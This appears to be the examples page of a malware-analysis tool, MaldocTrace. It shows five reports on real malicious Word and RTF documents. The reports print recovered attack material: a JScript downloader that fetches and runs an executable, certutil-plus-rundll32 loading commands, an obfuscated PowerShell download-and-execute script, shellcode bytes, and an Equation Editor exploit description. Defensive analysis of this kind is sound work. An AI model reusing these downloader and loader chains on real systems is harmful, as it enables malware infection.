# Examples

The five reports below come from real malicious documents, analysed with MaldocTrace 0.7.0, and show the main recovery paths. Long blobs are shortened with `…` (the full values are in the JSON output), and malicious hosts are replaced with reserved example names.

## 1. UTF-7 shellcode loader (`MultiByteToWideChar` → `EnumUILanguages`)

The macro fills a byte array with UTF-7 text and copies it into RWX memory with `MultiByteToWideChar(65000, …, VarPtr(buf(0)), …)`. It then runs the memory through an `EnumUILanguages` callback. MaldocTrace resolves `VarPtr` to the array, captures the buffer and decodes the UTF-7 statically. The result is x64 shellcode (`90 55 48 89 e5` = `nop; push rbp; mov rbp,rsp`).

```
$ maldocTrace analyze 394c97cc9d567e556a357f129aea03f737cbd2a1761df32146ef69d93afc73dc.doc
Verdict: MALICIOUS (risk 100/100)
  +60 1 command(s) the document runs were recovered (first: +VZCJSFXlgUiA7A-\x00+6AA-\x00\x00+SF3tg0gSTY1IL8LHA3I-\x00+EfYxgEgbwf//SHXKgfNvq…)
  +60 1 decoded payload(s) are executable code
  +25 macros present (1 auto-run entry point(s))
  +5 1 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: 394c97cc9d567e556a357f129aea03f737cbd2a1761df32146ef69d93afc73dc.doc (60418 bytes)
SHA-256: 394c97cc9d567e556a357f129aea03f737cbd2a1761df32146ef69d93afc73dc
Format: ooxml
Status: partial | Macros: present
Operational: completed | Semantic coverage: partial

-- Recovered commands --
  [command-1] In-memory payload via MultiByteToWideChar
      Command: +VZCJSFXlgUiA7A-\x00+6AA-\x00\x00+SF3tg0gSTY1IL8LHA3I-\x00+EfYxgEgbwf//S…
      Receiver: kernel32.MultiByteToWideChar
      Source: ThisDocument.lllIiIjLliJjJIlJ:113 (inherited=false)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved

-- Decoded payloads and recovered scripts --
  [payload-1] UTF-7 buffer (ljLLJJLJjjjjJijI(0))
      Category: binary | 1858 bytes | sha256=063d85ce18b08987b75b57c5e01d1d7e8183b54d56c4473eca415285cb28a555
      Encoding: UTF-7 → UTF-16LE
      File type: shellcode
        XOR decoder stub at offset 0x24 (key 0x1B)
        single-byte XOR key 0xE4 reveals: hxxp://host7.example[.]invalid/agE7nqQLgssuVeUY/OGHAYZZFhfCtspqorBFNYMrx…
      Content (hex, first 256 of 1858 bytes; full content in JSON decoded_payloads):
        90554889e5554881ec80000000e8000000005d4883ed12488d4d2f48c7c27203
        0000f61180311b48ffc148ffca75f381a86fe0c184e4e4e4a96fa4fca96984f4
        …
      Derived from: command-1
      Status: decoded

-- Entry points --
  ThisDocument.DoCUmeNT_OPEn  (Document_Open event)

-- Modules --
  ThisDocument  (document/class/designer, 137195 chars)

-- Simulated operations --
  #1 api_call [ThisDocument.lllIiIjLliJjJIlJ:112] -1  0 20480 12288 64
  #2 api_call [ThisDocument.lllIiIjLliJjJIlJ:113] → command-1
  #3 api_call [ThisDocument.lllIiIjLliJjJIlJ:114]  0 0 0

Reconstructed strings: 4395 (hidden; use --show-strings, or see decoded_strings in JSON)
```

## 2. Payload hidden in the document body (`certutil -decode` + `rundll32`)

The macro reads command fragments from paragraphs 2, 4, 6 and 8 of the document. Each one is cut with `Left()` to an exact length: `C:\Users\Public\`, `winmgmts:Win32_Process`, `Rundll32` and `Certutil -decode`. The macro then deletes the 3561-character decoy text and saves the rest of the body, a Base64-encoded PE, as `Ksh1.xls`. It decodes that file with `certutil` and loads the result with `rundll32`. MaldocTrace replays the whole chain over its simulated document and virtual file system and recovers the DLL.

```
$ maldocTrace analyze 7dbd8ecfada1d39a81a58c9468b91039.doc
Verdict: MALICIOUS (risk 100/100)
  +70 2 command(s) the document runs were recovered (first: Certutil -decode C:\Users\Public\Ksh1.xls C:\Users\Public\Ksh1.pdf)
  +60 1 decoded payload(s) are executable code
  +30 2 file(s) written by the macro or embedded in the document
  +25 macros present (2 auto-run entry point(s))
  +5 1 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: 7dbd8ecfada1d39a81a58c9468b91039.doc (850432 bytes)
SHA-256: dc40e48d2eb0e57cd16b1792bdccc185440f632783c7bcc87c955e1d4e88fc95
Format: cfb
Status: complete | Macros: present
Operational: completed | Semantic coverage: supported_subset

-- Recovered commands --
  [command-1] command
      Command: Certutil -decode C:\Users\Public\Ksh1.xls C:\Users\Public\Ksh1.pdf
      Receiver: Win32_Process.create
      Source: ThisDocument.SetTask:41 (inherited=true)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved
  [command-2] command
      Command: Rundll32 C:\Users\Public\Ksh1.pdf,In
      Receiver: Win32_Process.create
      Source: ThisDocument.SetTask:41 (inherited=true)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved

-- Decoded payloads and recovered scripts --
  [payload-1] certutil -decode output → C:\Users\Public\Ksh1.pdf
      Category: binary | 446976 bytes | sha256=fb07f875dc45e6045735513e75a83c50c78154851bd23a645d43ea853e6800ac
      Encoding: Base64 (certutil -decode)
      File type: PE32 DLL
        machine=0x014c
        subsystem=console
        entry_point=0x7d64
        compiled=2020-10-28T04:01:47Z
        sections=.text(70656 bytes, entropy 5.79), .rdata(24064 bytes, entropy 4.93), .data(2048 bytes, entropy 2.47), .rsrc(345088 bytes, entropy 7.97 packed?), .reloc(4096 bytes, entropy 6.25)
        imported_functions=76
        notable_imports[anti-analysis]=IsDebuggerPresent
        notable_imports[loader]=GetProcAddress
        notable_imports[network]=InternetOpenA,InternetOpenUrlA,InternetReadFile
        notable_imports[process]=CreateProcessA
      Note: input C:\Users\Public\Ksh1.xls written by event-3
      Note: loaded by command-2: Rundll32 C:\Users\Public\Ksh1.pdf,In
      Content (hex, first 256 of 446976 bytes; full content in JSON decoded_payloads):
        4d5a90000300000004000000ffff0000b8000000000000004000000000000000
        0000000000000000000000000000000000000000000000000000000008010000
        …
      Derived from: command-1
      Status: decoded

-- Storage timestamps (UTC) --
  Root Entry                           created -                    modified 2020-10-28T04:44:08Z
  Macros                               created 2020-10-28T04:44:08Z modified 2020-10-28T04:44:08Z
  Macros/VBA                           created 2020-10-28T04:44:08Z modified 2020-10-28T04:44:08Z

-- Entry points --
  ThisDocument.Document_Close  (Document_Close event)
  ThisDocument.Form_Close  (ActiveX/event handler ending _close)

-- Modules --
  ThisDocument  (document/class/designer, 1510 chars)

-- Simulated operations --
  #1 create_object [ThisDocument.Form_Close:24] winmgmts:Win32_Process
  #2 document_range_edit [ThisDocument.Form_Close:27]
  #3 document_saveas [ThisDocument.SaveAs3:38] C:\Users\Public\Ksh1.xls
  #4 document_saveas [ThisDocument.SaveAs3:38] C:\Users\Public\Ksh1.doc
  #5 wmi_process_create [ThisDocument.SetTask:41] → command-1
  #6 api_call [ThisDocument.Form_Close:29] 6000
  #7 wmi_process_create [ThisDocument.SetTask:41] → command-2

-- Reconstructed and embedded files --
  C:\Users\Public\Ksh1.xls sha256=9de083f693c144a38d697089f6560a2efe81b1ad1c5385ec07d6b41bb54b8ffe (595972 bytes)
  C:\Users\Public\Ksh1.doc sha256=9de083f693c144a38d697089f6560a2efe81b1ad1c5385ec07d6b41bb54b8ffe (595972 bytes)

Reconstructed strings: 20 (hidden; use --show-strings, or see decoded_strings in JSON)
```

`Form_Close` is a decoy name. It already runs inside `Document_Close`, so MaldocTrace does not replay it as a second entry point.

## 3. JScript through `MSScriptControl.ScriptControl`

The macro creates a `ScriptControl`, sets its language to JScript, adds a downloader through `AddCode` and then calls `Run "hexer"`. The JavaScript is reported as a **script payload**. `hexer` is reported as a **script function call**, not as an operating-system command. The `ScriptControl` object reaches the helper procedures through `ByRef` parameters, as it does in real VBA.

```
$ maldocTrace analyze 9eebae3cce1e63f01eaa6867ae8537cf19162527bb7e7d752282f0e20dc03a66.bin
Verdict: MALICIOUS (risk 60/100)
  +25 1 encoded payload(s) or script(s) decoded
  +25 macros present (1 auto-run entry point(s))
  +10 2 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: 9eebae3cce1e63f01eaa6867ae8537cf19162527bb7e7d752282f0e20dc03a66.bin (178819 bytes)
SHA-256: 9eebae3cce1e63f01eaa6867ae8537cf19162527bb7e7d752282f0e20dc03a66
Format: ooxml
Status: complete | Macros: present
Operational: completed | Semantic coverage: supported_subset

-- Decoded payloads and recovered scripts --
  [payload-1] Script (JScript) via ScriptControl.AddCode
      Category: script | Language: JScript | 555 bytes | sha256=cbf2ae49467472c81c8d7dc3492cae31073050a6ab41414a12a0e82c9f6ff7fa
      Defines: hexer
      Content:
        function hexer () { var shell = new ActiveXObject ("WScript.Shell");var fso = new ActiveXObject ("Scripting.FileSystemObject");var tmp_path = fso.GetSpecialFolder( 2) + "\\\\" + fso.GetTempName();var stream = new ActiveXObject ("ADODB.Stream");stream.Open();stream.Type = 1;stream.Position = 0; var ass = new ActiveXObject("Microsoft.XMLHTTP");ass.open("GET", "hxxp://host1.example[.]invalid/load5.exe", 0);ass.send();stream.Write(ass.ResponseBody);stream.SaveToFile(tmp_path)… cmdrun = "cmd.exe /c " + tmp_path; shell.run(cmdrun, 0); }
      Derived from: event-2
      Status: recovered

-- Script engine calls (not OS commands) --
  [script-call-1] JScript MSScriptControl.ScriptControl.Run → hexer()
      Defined in: payload-1
      Source: ThisDocument.enamwy0:1403 (inherited=true)
      Execution: not_executed

-- Entry points --
  ThisDocument.AutoOpen  (AutoOpen)

-- Modules --
  ThisDocument  (document/class/designer, 28600 chars)

-- Simulated operations --
  #1 create_object [ThisDocument.eqxomy:1407] MSScriptControl.ScriptControl
  #2 script_add_code [ThisDocument.glufvaqv:1395] → payload-1
  #3 script_run [ThisDocument.enamwy0:1403] → script-call-1
  #4 document_range_edit [ThisDocument.ujsorzyca:1448]

Reconstructed strings: 292 (hidden; use --show-strings, or see decoded_strings in JSON)
```

## 4. PowerShell `-EncodedCommand` through WMI

The macro starts PowerShell through `winmgmts:Win32_Process.Create`. MaldocTrace decodes the Base64/UTF-16LE command and statically folds the `'ht'+'tp'+…` concatenations (nothing is executed). It then extracts the complete download URLs. Fragments such as `http://o` are never reported as URLs. The Base64 is printed in full only once; the other sections refer to it as `command-1`.

```
$ maldocTrace analyze PO-465514-180820.doc.bin
Verdict: MALICIOUS (risk 100/100)
  +60 1 command(s) the document runs were recovered (first: powersheLL -e JABPAGcAbwB1AF8ANQAxAD0AKAAnAFEAdAA3ACcAKwAnADEAJwArACcAdABsADUAJw…)
  +25 1 encoded payload(s) or script(s) decoded
  +25 macros present (1 auto-run entry point(s))
  +20 11 network indicator(s)
MaldocTrace 0.7.0 (schema 1.7.0)
File: PO-465514-180820.doc.bin (178840 bytes)
SHA-256: 044aa7e93ec81b297b53aaebad9bbac1a9d754219b001aaf5d4261665af30bc7
Format: cfb
Status: partial | Macros: present
Operational: completed | Semantic coverage: partial

-- Recovered commands --
  [command-1] PowerShell
      Command: powersheLL -e JABPAGcAbwB1AF8ANQAxAD0AKAAnAFEAdAA3ACcAKwAnADEAJwArACcAdABsADUAJwApADsA…
      Receiver: Win32_Process.Create
      Source: Qh300jh2fz8xvw.Hbpixwncmtfs0n:120 (inherited=true)
      Discovery: emulated_call
      Execution: simulated
      Resolution: resolved

-- Decoded payloads and recovered scripts --
  [payload-1] PowerShell EncodedCommand
      Category: encoded_command | Language: PowerShell | 2514 bytes | sha256=5d577b5d9853ff67f14930be4c6c1069c498760cb0276d986d95f8d300773632
      Encoding: Base64 → UTF-16LE
      Content (normalized: powershell_string_concatenation; raw in JSON):
        $Ogou_51=('Qt71tl5');.('new-item') $ENV:tEmp\OFFICE2019 -itemtype DiREctorY;[Net.ServicePointManager]::"S`eCUriTy`PrOT`OC`Ol" = ('tls12, tls11, tls');$Qakfo0q = ('Z0fv3kbg');$Brv35rs=('E6h4nkn');$Ec9w4e0=$env:temp+(('N3pOffice2019N3p… NET.webcLIEnt;$Innewc_=('hxxp://host2.example[.]invalid/a/*hxxp://host3.… in $Innewc_){try{$Y7jmxz8."DoW`NLoAd`Fi`LE"($Msuonh8, $Ec9w4e0);$Ui3l49g=('Dohxbzg');If ((&('Get-Item') $Ec9w4e0)."lEng`Th" -ge 31451) {&('Invoke-Item')($Ec9w4e0);$Cwio_h5=('E6vp7vw');break;$Tay50lk=('Ph10gb…
      Derived from: command-1
      Status: decoded

-- Storage timestamps (UTC) --
  Root Entry                           created -                    modified 2020-08-18T08:20:01Z
  Macros                               created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/VBA                           created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw                created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw/i05            created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw/i07            created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw/i08            created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z

-- Entry points --
  G6srlicitafymaaqhy.Document_open  (Document_Open event)

-- Modules --
  G6srlicitafymaaqhy  (document/class/designer, 365 chars)
  Qh300jh2fz8xvw  (document/class/designer, 10724 chars)

-- Simulated operations --
  #1 create_object [Qh300jh2fz8xvw.Hbpixwncmtfs0n:64] winmgmts:win32_Process
  #2 create_object [Qh300jh2fz8xvw.Vvdiedgnt3d:143] winmgmts:win32_ProcessstartuP
  #3 wmi_process_create [Qh300jh2fz8xvw.Hbpixwncmtfs0n:120] → command-1

Reconstructed strings: 98 (hidden; use --show-strings, or see decoded_strings in JSON)
```

## 5. Equation Editor exploit in an obfuscated RTF (no macros)

The RTF hides an `Equation.3` object behind junk control-word parameters, ignorable groups and a corrupted OLE1 header. MaldocTrace decodes `\objdata` the way Word does. It then finds the oversized MTEF `MATRIX` record and extracts the bytes that follow it, which are the first-stage shellcode.

```
$ maldocTrace analyze "Project No.88719_ECOFIX.rtf.bin"
Verdict: MALICIOUS (risk 100/100)
  +15 medium static finding: ole_link
  +15 medium static finding: ole_autoupdate
  +40 high static finding: embedded_ole
  +60 high static finding: equation_editor_exploit
MaldocTrace 0.7.0 (schema 1.7.0)
File: Project No.88719_ECOFIX.rtf.bin (123376 bytes)
SHA-256: 4488de9b8c97006d9784b08dd4d8d41de2473253dd4d58e93e8b2a68eb6a97db
Format: rtf
Status: complete | Macros: absent
Operational: completed | Semantic coverage: supported_subset

-- Static findings --
  [finding-1] ole_link (medium)
      Location: rtf offset 14547
      Detail: object declared as a link (\objautlink/\objlink): Word refreshes it from its source
  [finding-2] ole_autoupdate (medium)
      Location: rtf offset 14610
      Detail: \objupdate makes Word load the object when the document opens, without user interaction
  [finding-3] embedded_ole (high)
      Target: EquATioN.3
      Location: rtf \objdata at offset 14584
      Detail: embedded OLE object of class EquATioN.3 (1414 bytes); Equation Editor object (EQNEDT32.EXE, a frequent exploit target); MTEF MATRIX record declares 236 rows x 30 columns, overflowing Equation Editor's partition buffer (CVE-2018-0798)
  [finding-4] equation_editor_exploit (high)
      Target: 000000000000000000000000000000000000000000000000500645000000000000000000… [truncated display: 2048 bytes; full value in JSON static_findings]
      Location: rtf \objdata at offset 14584
      Detail: MTEF MATRIX record declares 236 rows x 30 columns, overflowing Equation Editor's partition buffer (CVE-2018-0798); target is the bytes after the malformed record (hex; usually the first-stage shellcode)
```

## Dumping payloads

```
$ maldocTrace analyze 7dbd8ecfada1d39a81a58c9468b91039.doc --format json --dump-payloads ./dumps > report.json
dumped dumps/dc40e48d…/payload-1.bin      # the PE32 DLL (sha256 fb07f875…)
dumped dumps/dc40e48d…/artifact-1.bin     # C:\Users\Public\Ksh1.xls as written by the macro
dumped dumps/dc40e48d…/artifact-2.bin     # C:\Users\Public\Ksh1.doc
dumped dumps/dc40e48d…/manifest.json
```

For every file, `manifest.json` records the evidence ID, payload kind, detected file type, origin path, provenance (`written by event-3`, `loaded by command-2`) and both the report's sha256 and the written file's sha256.
